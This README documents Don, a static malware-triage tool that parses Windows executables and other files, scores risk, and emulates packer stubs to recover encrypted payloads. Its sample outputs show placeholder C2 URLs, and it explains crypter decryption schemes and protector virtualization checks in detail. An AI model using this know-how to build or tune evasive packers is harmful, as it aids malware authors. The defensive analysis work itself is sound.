<div align="center">

# DON

# Moved to Codeberg: https://codeberg.org/857seif/don-pe-analyzer
This repo is now a read-only mirror. New commits, releases and issues are on Codeberg.


### Static analyzer for Windows programs and many other file types

**Read what is inside a file without ever running it.**

`native desktop app (egui)` · `command line` · `static analysis only` · `nothing is ever executed`

</div>

---

> **Important, in one sentence:** Don reads files. It never runs them. Everything in this document describes reading, parsing, scoring and reporting. The only things that touch the network are features you set up yourself and confirm (a VirusTotal hash lookup, a CAPE server you host, an optional AI summary provider), and each one says so on screen.

> **About the build:** the desktop window is a **native egui application**. It is **not** a Tauri or web-view app. The program ships as two binaries: `don` (the command line) and `don-gui` (the window). Both use the same analysis engine, so the window and the terminal print the same results.

## Download

The current build is the [V1 release](https://github.com/857seif/don-pe-analyzer/releases/tag/V1): 64-bit, no installer, nothing to configure.

| Platform | Download |
|---|---|
| Windows 10/11, x64 | [don-windows-x86_64.zip](https://github.com/857seif/don-pe-analyzer/releases/download/V1/don-windows-x86_64.zip) - the window (`don-gui.exe`) and the command line (`don.exe`) · [don.zip](https://github.com/857seif/don-pe-analyzer/releases/download/V1/don.zip) - `don.exe` on its own |
| Linux, x64, glibc 2.35 or newer | [don-linux-x86_64.zip](https://github.com/857seif/don-pe-analyzer/releases/download/V1/don-linux-x86_64.zip) - the window (`don-gui`) and the command line (`don`) |

[Live site](https://857seif.github.io/don-pe-analyzer/) · [Live demo](https://857seif.github.io/don-pe-analyzer/demo.html), the window rebuilt from two real runs with nothing executing · [CHANGELOG.md](CHANGELOG.md) · [CREDITS.md](CREDITS.md)

## Contents

- [Download](#download)
- [1. What Don is](#1-what-don-is)
- [2. Safety model (read this once)](#2-safety-model-read-this-once)
- [3. Quick start](#3-quick-start)
- [4. Screenshots](#4-screenshots)
- [5. The Summary tab](#5-the-summary-tab)
- [6. The Structure tab](#6-the-structure-tab)
- [7. The Code tab](#7-the-code-tab)
- [8. The Data tab](#8-the-data-tab)
- [9. The Runtime tab](#9-the-runtime-tab)
- [10. Settings and VirusTotal](#10-settings-and-virustotal)
- [11. The Views tab: thirteen focused reports](#11-the-views-tab-thirteen-focused-reports)
- [12. Triage, exports and shortcuts](#12-triage-exports-and-shortcuts)
- [13. The CLI tab](#13-the-cli-tab)
- [14. Command line reference](#14-command-line-reference)
- [15. Optional integrations (need your own setup)](#15-optional-integrations-need-your-own-setup)
- [16. Worked example: a ransomware-like look-alike](#16-worked-example-a-ransomware-like-look-alike)
- [17. Other file types](#17-other-file-types)
- [18. Which programming languages can Don analyze?](#18-which-programming-languages-can-don-analyze)
- [19. Concepts, glossary and FAQ](#19-concepts-glossary-and-faq)
- [20. Research references](#20-research-references)
- [Appendix A. Complete help text](#appendix-a-complete-help-text)
- [Appendix B. Extra real outputs](#appendix-b-extra-real-outputs)
- [Appendix C. Static VMProtect unpacking](#appendix-c-static-vmprotect-unpacking)

## Find it by task

| I want to | Go to |
|---|---|
| know whether a file is dangerous, fast | [5.1 Overview](#51-overview), then the Triage button ([12](#12-triage-exports-and-shortcuts)) |
| see why a verdict was reached | [5.1 Overview](#51-overview) ("Why this verdict"), the `why` command ([14.1](#141-looking-inside-a-pe-file)) |
| identify the packer and get the payload out | [6.5 Packers](#65-packers), [6.5a emulator-assisted unpack](#65a-recovering-an-encrypted-payload-emulator-assisted-unpack) |
| decode an encrypted or compressed blob | [6.5b Decode](#65b-reading-a-payload-that-is-encrypted-or-compressed-decode) |
| know whether a protector virtualizes the entry | [6.5c the virtualization journal](#65c-how-don-decides-a-sample-is-virtualized-and-what-it-will-not-claim) |
| analyse a JAR, APK, Office document, script or ELF | [17 Other file types](#17-other-file-types) |
| watch the emulator step through a stub | [9.1 Sandbox](#91-sandbox-emulator) |
| find out why a run stopped where it did | [9.1a Asking the emulator what happened](#911a-asking-the-emulator-what-happened-command-line) |
| send a sample to my own CAPE server | [9.2 Dynamic](#92-dynamic) |
| hand a sample to an isolated VM | [9.3 VM hand-off](#93-vm-hand-off) |
| export a report, a case folder or YARA | [12 Triage, exports and shortcuts](#12-triage-exports-and-shortcuts) |
| run everything from a terminal | [14 Command line reference](#14-command-line-reference) |
| set up VirusTotal or an AI summary | [10 Settings and VirusTotal](#10-settings-and-virustotal) |
| read the full text of every command | [Appendix A](#appendix-a-complete-help-text) |

---

## 1. What Don is

Don is a static file analyzer. You give it a file, and it tells you what the file is, how it is built, what it could do, and why it reached its verdict. It is made for first-look triage: the question "what is this file, and should I worry?" answered in seconds, with the evidence shown next to every statement.

Don started as a Windows PE (Portable Executable) analyzer, and PE files (`.exe`, `.dll`, `.sys`) still get the deepest reports. It also understands scripts, Java archives, Python bytecode, Electron packages, Linux ELF files, Android packages, Office documents, installers and ZIP archives. It decides the file type from the **content**, not from the extension, and it tells you when the name and the content disagree.

### 1.1 The three ideas behind everything

1. **Static means no execution.** Don parses bytes. It decodes headers, tables, strings, code and embedded data. It never starts the program, never loads it into a process, and never opens a document in its application.
2. **Capability is not proof.** A finding such as "debugger check" or "process injection API" means the file *contains* the means to do something. It does not mean the file did it. Don says this in its own output, again and again, on purpose.
3. **Every verdict is explainable.** Scores come from named rules and named findings. The `why` command and the Triage panel list the reasons, so a false alarm can be judged by a person.

### 1.2 What Don is not

- It is not an antivirus. It does not quarantine or remove anything.
- It is not a sandbox. The Sandbox tab is an *emulator* that interprets instructions inside Don (see section 9). The file is never run on your computer.
- It does not give a final "safe" verdict. A clean result means "no known bad pattern found", not "proven safe".
- It does not rebuild original source code. Pseudo C, Java pseudo source and Python pseudo source are approximations made from machine code or bytecode.

## 2. Safety model (read this once)

| Topic | What Don does | What Don never does |
|---|---|---|
| Opening a file | Reads the bytes and parses them | Run it, load it as a library, or call its code |
| Unpacking | Decodes UPX (and a few other open formats) itself and writes a new `.unpacked` file next to the original | Run the unpacked program. The new file is only re-parsed, and Don reports it as *structurally valid* when the headers parse |
| Emulation | Interprets instructions one at a time inside Don, with fake files, registry and network | Execute the file on your CPU as a real process |
| Archives | Extracts entries in memory and scans them | Write archive contents to disk (unless you ask for an extract option such as `asar --extract`) |
| VirusTotal | Sends the **SHA-256 hash only** for a lookup | Upload the file unless you press the separate upload button (GUI) or add `--upload --yes` (command line) |
| CAPE server | Uploads only to **your own** server, only after you confirm (`--yes`) | Upload anywhere else. The file is never run on your own computer |
| VM hand-off | Prepares a package and checklist for **your own** isolated, offline virtual machine | Touch the virtual machine |
| API keys | Stores keys you type in Settings as plain text in a local config file, and never sends them anywhere except the service they belong to | Print a saved key back on screen in full |

Practical advice that goes with the tool:

- Analyze unknown files on a machine you can afford to lose, or inside an isolated virtual machine with networking off, and use static tools such as Don **first**.
- Keep real samples away from synced folders and mail clients.
- When Don shows a URL, domain or IP address, treat it as a clue to look at, not as a link to click.

## 3. Quick start

### 3.1 Window

1. Start `don-gui`, press **Open File** (top right), and choose a file. You can also start `don-gui FILE` from a terminal.
2. You land on the **Summary** tab. The top bar shows the file name, a **rules** badge (`rules: low 10/100`) and an **API capability** badge (`ELEVATED 23/100`).
3. Use the nine main tabs: **Summary, Structure, Code, Data, Runtime, Settings, CLI, Views, VirusTotal**. Most have a second row of smaller tabs.
4. The left rail names every section: **Summary, Structure, Code, Data, Runtime, Settings, CLI, Views, VirusTotal**. The open section is filled with the accent, and its pages sit in the second column of the rail beside it, so the page you want is always one click away and the navigation never wraps or hides a page. Hovering a page shows one line about what it is for.
5. Press **Ctrl+K** to jump to any page, or to reach the actions (open a file, triage the loaded file, settings). **Ctrl+O** opens a file, **Ctrl+Left/Right** steps through the pages.
6. Press **Triage** for the quick verdict panel, or **Export report** and the **Export…** menu next to it (case folder, YARA rule, STIX bundle, IOC JSON, recovered source) for files you can share.

The bottom bar always shows the file path, size and architecture on the left, and the words *static analysis only: the file is never executed* on the right.

![The Overview page of a signed 64-bit test program: file size, architecture and compiler on the top row, the PE header, the verdict card with its reasons, and the hashes card](docs/screenshots/overview.png)

### 3.2 Terminal

The pattern is always the same:

```
don FILE COMMAND [OPTIONS]
```

For example:

```
don t64.exe info
don t64.exe imports
don t64.exe triage
don t64.exe report --html out.html --md out.md
don /path/to/folder triage --csv
```

If you leave out the command, Don runs `info`. Add `--json` to almost any command to get machine-readable output for your own scripts. Run `don --help` for every command, or `don FILE COMMAND --help` for one command.

### 3.3 Building it yourself

```
cargo build --release
```

The binaries land in `target/release/` (`don` and `don-gui`). Always pass `--release`: a debug build is several times larger and much slower, and it is not what you want to hand to anyone. The release profile in `Cargo.toml` strips symbols; otherwise it is the default release profile - optimised, no LTO, the default number of codegen units. A release build is a single self-contained executable with no runtime to install.

A released Windows build runs on Windows 10 and newer. It does not run on Windows 7 or 8.x: the Rust toolchain that builds it takes Windows 10 as its minimum, and the standard library imports `GetSystemTimePreciseAsFileTime`, which those versions do not have. Section 3.4 describes building your own copy for Windows 7. That build is not a supported artifact and it is not what a release produces.

### 3.4 Windows 7

A released artifact does not run on Windows 7. This section is for building your own copy, on your own machine. It is not a supported artifact and the release build does not produce it.

Don's own code uses nothing newer than `GetSystemTimeAsFileTime`, which exists since Windows 2000. The obstacle is the standard library: a current Rust toolchain targets Windows 10+, and its `SystemTime` imports `GetSystemTimePreciseAsFileTime`, which Windows 7 does not have. The fix is to build the standard library for the Windows 7 target:

```
rustup toolchain install nightly
rustup component add rust-src --toolchain nightly
cargo +nightly build --release -Z build-std --target x86_64-win7-windows-msvc
```

`x86_64-win7-windows-msvc` is a tier 3 target, which means rustup does not ship it: `rustup target add` has nothing to install for it, and that is why the build above uses `-Z build-std` and compiles std from source. It is an MSVC-ABI target, so the Visual Studio C++ workload must be installed for its linker, and the build is run on Windows. The binaries land in `target/x86_64-win7-windows-msvc/release/`.

This has not been run on Windows 7 here, so treat it as a recipe, not a tested result: only a run on the target machine proves it.

### 3.5 Tests

```
cargo test --release --features gui -- --test-threads=1
```

The suite reads binary fixtures from `tests/fixtures/`, and those binaries are not in the repository. Build them first:

```
tools/build-fixtures.sh
```

It runs the generators in `tests/fixtures/` and packs the UPX fixtures with `DON_UPX`, a `upx` on `PATH`, or `tools/upx.exe` on Windows. It ends by printing every fixture the tests read that it could not build, so a fixture that needs a compiler or an external sample is named instead of silently missing.

## 4. Screenshots

Every page below is a live capture of Don on a real sample. Click any image to open it full size.

### Summary

![Don summary page showing the verdict, score and file facts](docs/screenshots/summary-overview.png)

![Summary behaviour section listing process, registry and network activity](docs/screenshots/summary-behavior.png)

![Summary MITRE ATT&CK table with technique IDs and names](docs/screenshots/summary-mitre-attack.png)

![Summary anomalies list showing what the sample does differently from a normal binary](docs/screenshots/summary-anomalies.png)

### Structure

![Structure profile with PE header fields, subsystem, entry point and section count](docs/screenshots/structure-profile.png)

![Structure sections table with permissions, entropy and raw sizes](docs/screenshots/structure-sections.png)

![Structure imports page listing imported DLLs and their functions](docs/screenshots/structure-imports.png)

![Structure resources page listing resource types, languages and sizes](docs/screenshots/structure-resources.png)

![Structure compiler page showing compiler and linker evidence](docs/screenshots/structure-compiler.png)

![Structure advanced page with TLS callbacks, exception data and debug directory entries](docs/screenshots/structure-advanced.png)

### Code

![Code functions list with recovered functions, sizes and call counts](docs/screenshots/code-functions.png)

![Code pseudo-C view of a recovered function](docs/screenshots/code-pseudo-c.png)

![Code interesting APIs list with the APIs that matter for analysis](docs/screenshots/code-interesting-apis.png)

![Code crypto page listing detected crypto constants and algorithms](docs/screenshots/code-crypto.png)

![Code hex view of the raw bytes with the ASCII column](docs/screenshots/code-hex.png)

![Code reverse engineering page with decompiled output](docs/screenshots/code-reverse-engineering.png)

### Data

![Data strings page with a filterable list of extracted strings](docs/screenshots/data-strings.png)

![Data network IOCs page listing extracted URLs, hosts and IP addresses](docs/screenshots/data-network-iocs.png)

![Data rules page showing the signature rules that fired with their evidence](docs/screenshots/data-rules.png)

### Packers

![Packers page showing the MPRESS unpack verdict with recovered imports](docs/screenshots/packers-mpress-verdict.png)

![Packers page showing a successfully unpacked MPRESS sample](docs/screenshots/packers-mpress-unpacked.png)

![Packers page showing a VMProtect sample detected and reported as not unpacked](docs/screenshots/packers-vmprotect-detected.png)

### Views

![Views command views page listing the built-in analysis views](docs/screenshots/views-command-views.png)

![Views graph page with the call graph node and edge table](docs/screenshots/views-graph.png)

![Views call graph page listing callers and callees](docs/screenshots/views-callgraph.png)

![Views cross references page listing every reference to a selected address](docs/screenshots/views-xrefs.png)

### VirusTotal

![VirusTotal page showing the hash lookup, 9 of 54 engines flagging the sample, file details and vendor verdicts](docs/screenshots/virustotal-lookup.png)

### Runtime

![Runtime VM handoff page showing the handoff plan for the selected sample](docs/screenshots/runtime-vm-handoff.png)

### CLI

![CLI command list showing the available Don commands and flags](docs/screenshots/cli-commands.png)

## 5. The Summary tab

The Summary tab is the first screen of a report. Everything you need for a first look is on one page. It has four smaller tabs: **Overview, Anomalies, Behavior, MITRE ATT&CK**.

### 5.1 Overview

At the top, four cards give the **file size**, the **architecture** (for example `x86-64 (AMD64)` with `PE32+`), the **compiler** guess (for example `MSVC`, linker 10.0) and the **average entropy** (for example `6.09`, marked *Elevated* when high).

Entropy is a measure of how random the bytes are, on a scale up to 8. Ordinary code and text sit lower. Compressed or encrypted data sits close to 8. Very high entropy often means the data is packed or encrypted, but it is only a hint.

Below the cards:

| Card | What it shows |
|---|---|
| **PE Header** | DOS and PE signatures, machine, number of sections, time date stamp, symbol table fields, optional header size, magic, linker version, sizes of code and data, entry point address, base of code, image base and size, subsystem, characteristics and DLL characteristics. A note reminds you that compile timestamps are forgeable. |
| **Packing verdict** | A label such as `NORMAL` with a score out of 100 (`0/100`), and whether the file is signed or `unsigned`. A file that is plainly encrypted reads `ENCRYPTED / NOT STATICALLY RESOLVABLE` in red instead of a quiet score. |
| **Detected Packers** | The packers or protectors found, or `none`. |
| **Top MITRE Techniques** | The strongest matched ATT&CK techniques with a percentage bar (for example `T1027 Obfuscated Files or Information`). |
| **Network IOCs** | Network indicators found in the file, such as an IP address, with a note when it also matches a version-number pattern. |
| **Interesting Strings** | Strings worth reading, with their location (for example a PDB path in `.rdata`). |
| **Interesting APIs** | Imported functions grouped by category: `anti-debug`, `dynamic resolution`, `execution`, and more. Imports that ship in nearly every modern executable (IsDebuggerPresent, GetProcAddress, LoadLibrary, FindFirstFile, VirtualProtect, service and registry plumbing) are listed apart as **common capability**: they say what the program can do, not what this file does. |
| **Hashes** | SHA-256, MD5, import hash (imphash), ssdeep fuzzy hash, and the PDB path, each with a copy button. |

**A hidden or encrypted payload is never reported as quiet.** When most of the file's bytes sit in one high-entropy section, or the entry point itself is in ciphertext, or a single non-executable data section of at least 32 KB holds at least 30% of the file at entropy 7.5 or higher, the packing verdict becomes `encrypted / not statically resolvable` and the reasons carry the evidence: the section name, its entropy, its share of the file, and the import count. One line states the limits plainly: Don does not unpack unknown crypters, and direct syscalls and user-mode injection into a real system process are beyond the built-in emulator, so the honest answer for such a sample is *encrypted, statically opaque, needs a sandbox or kernel-level tracing*, not "nothing found". Dynamic evidence cannot pull that level back down.

In the top bar, the **rules** badge shows the detection-rule verdict and score (`rules: low 10/100`), and the **API capability** badge shows how much risky-API capability was found (`ELEVATED 23/100`). For non-PE files the bar shows a **static scan** score instead.




### 5.2 Anomalies

Anomalies collects structural oddities that packers and injectors leave behind: unusual section names, very high entropy, suspiciously few imports, and similar facts. Each one is a fact about the file, not a verdict. When nothing is found, Don says `no structural anomalies found`.

### 5.3 Behavior

Behavior turns APIs, strings and opcodes into **possible capabilities**. The top card, "What is it? (heuristic guess)", gives a lead from static evidence, not a verdict. Below it, each matched behavior shows a severity (`low`, `medium`, `high`), a category (`anti-debug`, `anti-VM / anti-sandbox`, ...), a one-line description and the evidence (for example `IsDebuggerPresent`, or `GetTickCount` and `QueryPerformanceCounter` for timing checks). The key word is *possible*: a hit means the capability exists, not that it was used.

### 5.4 MITRE ATT&CK

MITRE shows a **capability score** (`23/100 (moderate)`) and the ATT&CK techniques suggested by the imports, each with the API names that matched (for example `T1622 Debugger Evasion` from `IsDebuggerPresent`, `T1059 Command and Scripting Interpreter` from `CreateProcessW`). The page states plainly that imports suggest capabilities and do not prove behavior.

## 6. The Structure tab

Structure shows how the file is built. It has six smaller tabs: **Sections, Imports, Resources, Compiler, Packers, Advanced**.

### 6.1 Sections

One row per section with name, virtual address, virtual size, raw offset, raw size, flags and an entropy bar. Flags use `R-X` style letters. Red means writable plus executable, orange means very high entropy (possibly packed), and compressed debug sections are treated as normal. Under the table: **High-entropy regions** (where in the file the random-looking data actually lives, using a 256-byte sliding window) and **Section hashes** (SHA-256 of each section's raw bytes, so you can compare two samples and see which sections changed).

### 6.2 Imports

Imported functions grouped by DLL, including delay-loaded ones, with a count of functions and DLLs and the number of exports. Reading imports tells you which Windows features the file asks for.

### 6.2a Naming an import that has no name (the offline export catalogue)

Most imports carry their name. When one does not, Don has to say what a number means without a Windows install to ask. A data file that ships with Don answers it: `data/export-catalogue.bin`, 132 KB, holding module names, export names, ordinals and forwarders, read by the emulator and by the import view.

Every entry carries its provenance, and the sentence Don prints says which one it is:

- **export table**: read from the module's own export directory. Authoritative, and the only source of ordinals.
- **ordinal table**: a short table of ordinals that are stable across Windows versions (ws2_32, wsock32, oleaut32).
- **API metadata**: the name and the module come from the Windows API metadata our own dependency tree carries. It says Microsoft declares that function as belonging to that module. It is not a read of that module's export table, and it has no ordinals.

What it carries today: 313 modules and 18,254 names, among them kernel32 (1,349), user32 (761), ntdll (631), advapi32 (618), ws2_32 (160 plus 28 ordinals), oleaut32 (405 plus 24 ordinals), and 59 api-set stubs. What it does not carry: ordinals for any metadata module, and nothing at all for msvcrt or ucrtbase. An ordinal import from kernel32 is therefore reported as unresolved, with the reason, and never with a nearby name.

To rebuild it, or to replace it with a real table read:

```
cargo run --no-default-features --example exportcat -- data/export-catalogue.bin <paths>
```

A path may be a PE file or a directory, and directories are walked. Pointing it at `C:\Windows\System32` produces the authoritative version with real ordinals and forwarders, reading export directories only; nothing is executed. The output is deterministic, so the same inputs give a byte-identical file, and a test rebuilds the committed one and compares. When the bindings source is not on the machine, that test fetches it first (`cargo fetch --target x86_64-pc-windows-msvc`), so a clean clone enforces the check instead of skipping it; set `DON_OFFLINE` to keep a run off the network, and the test then says it did not run rather than passing quietly.

### 6.3 Resources

The resource tree (icons, version, manifest), the **version information** (company, file description, file version, internal name, legal copyright, original file name, product name), and the interpreted **manifest** (for example `requestedExecutionLevel asInvoker`). A small card also shows TLS callbacks, relocation counts, certificates and overlay.

### 6.4 Compiler

Don tries to tell what built the file: the language and the toolchain, with the evidence it used (rich header, linker version, runtime strings). The Rich header table lists the Microsoft tool ids and build numbers seen. An optional Detect It Easy command-line cross-check is shown as not set up unless you configure it. Don's own built-in signature database is always active.

### 6.5 Packers

Packers looks for protectors such as UPX, Themida and VMProtect. For a normal program the answer is a green **clean** badge. For a packed file you get the packer name, a confidence level and the evidence (section names such as `UPX0` and `UPX1`, the `UPX!` marker, a Detect It Easy signature match at the entry point), a **stub section analysis** (the section holding the entry point, very high entropy, writable plus executable, unusual names), a **decode preview (static)** with candidate keys and an **export decoded bytes** button, and an **unpack** area.

### 6.5a Recovering an encrypted payload (emulator-assisted unpack)

When a sample is encrypted or packed by something Don has no codec for, the stub is still ordinary code: it decrypts itself and then jumps into what it wrote. **unpack --emu** (the *try emulator-assisted* button) follows that.

What happens, in order:
1. The stub runs inside the built-in interpreter. Nothing is executed on your computer, ever.
2. Don watches memory for the hand-off: the first executed byte that lies inside a range the stub itself wrote. That address is the original-entry-point candidate. It is tracked byte by byte, not page by page, because a decryptor that writes its buffer inside its own code page would otherwise be mistaken for the hand-off. The report names the shape it saw: a jump into memory the stub allocated (`jump into memory the stub allocated itself (0x5000000, 4096 bytes written)`), a section hop (`section hop: entry point was in .text, execution continued in .data`), or a jump back into the same section after decrypting in place. It also separates a `call` from a jump: if execution comes back into the stub's own section afterwards, the report says the stub called the recovered code and got control back, because a stub that jumps never returns. The same distinction applies to a buffer the stub allocated for itself - `jump into memory the stub allocated itself (0x5000000, 4096 bytes written)` when control goes there for good, `the stub called code it wrote into memory it allocated itself (0x5000000, 4096 bytes written) and got control back` when it comes back.
3. `--steps` is the initial instruction budget, not a hard cap. While the stub is still writing memory the emulator may raise it, up to 5x and never above 100,000,000, because cutting a stub off in the middle of a write produces a useless image. The report always states the budget it actually ran, so a run that asked for 2,000 and ran 10,000 says 10,000 rather than looking like a bug.

3b. The waiting window is adaptive. A fixed budget used to cut long decryption loops in half, so Don keeps running while memory is still being written and stops 2,000 quiet steps after the last write. A hard ceiling ends a stub that never finishes, and says so.
4. Don dumps the memory and looks for a complete PE image in what the stub produced: inside the loaded image when the stub decrypts in place, and inside the buffers the stub allocated for itself when it decrypts into fresh memory.
4b. If there is no complete PE anywhere - the usual custom-packer shape, where the original sections are decrypted in place and execution jumps straight to the recovered code - Don rebuilds one from the live image: header block, section map and section table from the dump, entry point set to the OEP candidate, written next to the original as `<name>.rebuilt.exe`. That file is then parsed and re-read like any other, and the report says it is *structurally valid and re-parsed, never run*.
4c. Imports are rebuilt in that file. The interpreter hands every imported function a fake stub address, so the payload code's IAT slots hold addresses that mean nothing outside Don. Don finds every such address the payload actually uses, groups them by module (a `GetProcAddress` call is attributed to the module handle it came from), and appends a new `.idata` section: descriptors, import name table, IAT and hint/name strings, with each used slot repointed at its thunk. A rebuilt image therefore lists real imports instead of fake addresses.
5. A recovered image is analysed as a new file: sections, imports, strings, indicators and packer hits, and the payload itself is written next to the original as `<name>.recovered1.exe` (then `2`, `3` for further layers) so you can hand it to another tool. Writing a file is still not running it: the line in the report says "structurally valid and re-parsed, never run". A recovered layer is searched again for another layer, up to three deep, so a stub that unpacks twice reports *stub -> layer 1 -> layer 2* with what was found at each step.

On a self-built XOR crypter the outer file shows nothing at all, and the recovered layer prints the hidden address, for example:

```
recovered from allocated region 0x5000000 (4096 bytes written by the stub):
recovered layer 1: PE image at dump offset 0x0 (2048 bytes, 2 sections, 0 imported functions, entry RVA 0x1000)
  URLs inside the recovered image: hxxp://c2.example.tech/gate.php
  domains inside the recovered image: c2.example.tech
```

When nothing comes out, Don says so in plain words and the encrypted verdict stands. A failed recovery is never reported as a clean result.

The verdict is the part to read before the bytes. `RECOVERED` needs a clean finish, an entry point outside protector and data sections, and an entry section in which at least `TUNED_MIN_CHANGED_PERCENT` (10) percent and `TUNED_MIN_CHANGED_BYTES` (64) bytes differ from the packed file. Those two numbers came from the samples tested so far: stubs that only patch a section changed under 1 percent of it (PECompact cmd, 0.07 percent), while sections that really received decoded code changed 72 percent (Themida, partial run) and 95 percent (MPRESS `.MPRESS1`). They are tuned against these samples, not derived from a theory, so a sample outside that range can fall on the wrong side of the line. The entry tracker uses `TUNED_FILL_BYTES` (0x1000 distinct bytes written into an executable range), `TUNED_QUIET_STEPS` (100,000 steps without a write to that range) and `TUNED_BLOCK_BYTES` (64 KB grouping of writes outside the image). Those are guesses picked for the samples at hand. A tracker candidate means the protector filled a range and control entered it after it went quiet. That is never an unpack by itself, and the verdict rules above still decide what a file may be called.

`--json` prints the run as data: `verdict`, `steps`, `stop_reason`, `entry_rva`, `entry_section`, the verdict's own `passed` and `failed` rules, `files` (path and bytes for each file written), `write_then_execute_events` (a count of addresses where an instruction the run wrote was executed, or null when the run kept no such log) with `write_then_execute_dropped`, `stage_files` (path, bytes, and whether each one re-parses) with `stage_list_available` saying whether that list is complete, `emulator_notes`, `managed_payload` and `managed_note`, and `readable` (the copy written for a reader: its path, bytes, section count and report). The human report string is repeated as the last field, `report`, and it is the same text the terminal prints.

If a stub stops somewhere unexpected, `DON_EMU_TRACE=1 don FILE unpack --emu` prints the last 40 executed addresses with the register state at each one, which is usually enough to see which pointer went wrong and which instruction produced it. Add `DON_EMU_TRACE_FROM=0x140022760` (an address, hex) to capture the first 256 steps from that address instead of the trailing ring, which is what you want when the interesting part is early in a long run.

Honest limits, unchanged: this is 64-bit only; the interpreter models ordinary x86-64 and stops with a message when it meets something it cannot decode; direct syscalls, kernel-level tricks, and anything that only decrypts inside a real system process are out of reach; a recovered image is static material to read, not something Don runs. Tested on self-built crypter stubs (XOR in place, XOR into an allocated buffer, RC4, AES-128-CTR in place and into an allocated buffer, a two-layer chain, an in-place decryptor that jumps to the bytes it decrypted, and a stub that decrypts into `.data` and calls `VirtualAlloc`, `LoadLibraryA` and `GetProcAddress` from there), not on real in-the-wild crypters. On the last one the rebuilt image carries 4 imports in 2 modules, and the file parses back with the same list. The assembly for the RC4 and AES fixtures ships in `tests/fixtures/` so you can read the exact code the interpreter followed.

The unpack block on the Packers tab is always there, including when no packer signature matched - a custom stub has no name for Don to match, and that is exactly when the emulator path is the useful one. Press **unpack (static)**. Don decodes UPX itself (the official `upx -d` is only an optional fallback), writes the result next to the original with `.unpacked` in the name, then re-reads the new file and reports whether the structure is valid. *Structurally valid means the headers parse correctly. It does not mean the program is safe to run, and Don never runs it.* MPRESS, ASPack and packrec engines are built in as well. Be careful with what that means: MPRESS decodes a real MPRESS file (2.12-2.19, LZMAT stub) and writes an image with a rebuilt import table, while on every real ASPack file in our test corpus the static path still stops before it produces an image, says which stage failed, and the emulator-assisted button is what recovers the payload. The engines are real and they are tested against fixtures, but only MPRESS is proven end to end on a packed file today. Commercial protectors are detected but not unpacked, and failures are reported honestly. **try emulator-assisted** is the other button in the same block: it is the window's `unpack --emu` (section 6.5a), it shows the same lines the terminal prints, and it is the one to press when the file says "no packer detected" but still looks wrong.


How Don decides that an entry is virtualized, and what the journal refuses to claim, is section 6.5c.



### 6.5b Reading a payload that is encrypted or compressed (`decode`)

Plenty of files carry a second file inside them, encrypted or compressed, and nothing about the outer file says which method was used. `decode` tries the schemes that hand-written crypters and packers actually use, layer after layer, and says what it found instead of guessing:

- **Compression:** zlib, gzip, raw deflate, LZMA.
- **Encoding:** base64 and hex.
- **XOR:** single byte (brute forced), repeating key (derived from known plaintext such as `MZ` or a zlib header), and a repeating key with a single-byte XOR stacked on top - that single byte falls out of the zlib header, because it has to turn the first byte into `0x78` and the second into one of the three zlib flags.
- **Stream and block ciphers:** RC4, AES-128/192/256 in ECB, CBC (zero IV, or the 16 bytes stored in front of the payload) and CTR (counter 0 and 1), ChaCha20, and TEA/XTEA/XXTEA.

Keys come from the file itself: text strings, raw byte windows anywhere in the image, and the bytes around the payload. Every attempt is bounded by one time budget for the whole file, and the output names the region, the method, the key and every layer:

```
don FILE decode

decoded 1 layer(s) from section .data +0x510:
  layer 1: aes-128-ctr counter=0 key 000102030405060708090a0b0c0d0e0f  2288 -> 2288 bytes  (confidence 120)
recovered: PE image (2288 bytes)
  it is a Windows program: 2 section(s), 0 import(s)
  indicators:
    - http://c2.evil.tech/gate.php
    - c2.evil.tech
(decoded in memory and re-read statically; nothing was executed)
```

`--json` prints the same thing as data (`region`, `layers[]` with `method`, `key`, `in`, `out`, `confidence`, then `artifact` with the kind, size, indicators and strings). `--out FILE` writes the recovered blob if you want to look at it separately.

Two honest limits. A file that decodes to something is only *structurally valid and re-parsed*: Don reads the recovered bytes as a file, it does not run them, and "recovered PE image" means the headers parsed, not that the program is safe. And a payload whose key is not in the file at all - derived at runtime from something else - cannot be recovered this way; the report says nothing was decoded rather than inventing a result. When the stub itself can be followed, `unpack --emu` (section 6.5a) is the next step.

### 6.5c How Don decides a sample is virtualized, and what it will not claim

On a Themida or WinLicense sample, `unpack --emu` writes a journal. The first line is the evidence that earned it a journal at all: the entry point's first byte is a `call` whose target starts with a `pop`, the decompressor shape; or a protector-named section is reserved space with nothing on disk; or the run established a candidate boundary; or the run stopped before finishing after writing into a protector-named section. A section name on its own is not a reason. The test suite carries a file whose entry sits in a section called `.themida` and holds none of the protector's structure, and it gets no journal.

Every transfer the run recorded into bytes it wrote is listed with its handover checks. Five decide: **a**, a transfer into bytes the run wrote; **b**, no write-then-execute after the transfer; **c**, API calls or a stable stretch after the transfer; **f**, the run does not come back to the transfer target; **g**, after the transfer the code reads image data or calls an import. Two are printed and never decide: **d**, the target's section, and **e**, the target's byte shape, because on a build that decrypts its whole section before the hand-off the program's own code sits inside the protector's section too, and a prologue the mutation engine split has the same bytes as a dispatcher trampoline.

A check has three results, not two: `pass`, `FAIL`, and `not measured`. Not measured is what the journal says when the run did not record what the check needs, such as an API log that hit its cap or a write-then-execute event with no step. Not measured is not a fail, and it is not a pass either. The rule is one sentence: **a check that was not measured cannot certify an entry.** So when condition f cannot be measured, the entry line says none is certified, that nothing about it is claimed either way, and that this is what the run showed rather than a missing result.

There is a third outcome, and it is not a refusal. When the handover target, or a hop within thirteen of it, starts with `pushfq` (or holds a `pushfq` and a `movabs` key inside its first 16 bytes), and the executed code made no rip-relative data reference at all, the protector is running its own interpreter. The original program's native code is not in the image to name as an entry, so the journal says the protector virtualizes the entry: nothing failed, and there was nothing to certify. Condition g fails on such an entry by construction, and the journal says so where it prints the checks, so the failure is not read as evidence against the sample.

What the journal refuses to claim is that the sample is unpacked. Every verdict branch begins "detected, not unpacked:", and each one names what still has to pass: imports, and a rebuilt image. A byte count taken from a log that dropped entries is printed as a floor, or not printed at all, because a zero taken from a log with holes would not be a measurement.

### 6.6 Advanced

Deeper header details: **Exports**, **TLS callbacks**, **Certificate table**, **Config indicators (static)**, **Load Config**, **Debug info** (PDB path, GUID, age, `.pdata` entry count), **Embedded payloads** (PE, ZIP, RAR, 7z, CAB, gzip, ELF, OLE, PDF, LNK, single-byte-XOR PE), **Overlay** and **Relocations** (blocks, entries, DIR64 count). If a file has none of these, Don says so in words instead of showing an empty page.

## 7. The Code tab

The Code tab is for reading the program itself. Tabs: **Functions, Pseudo-C, Interesting APIs, Crypto, Hex, Reverse engineering**.

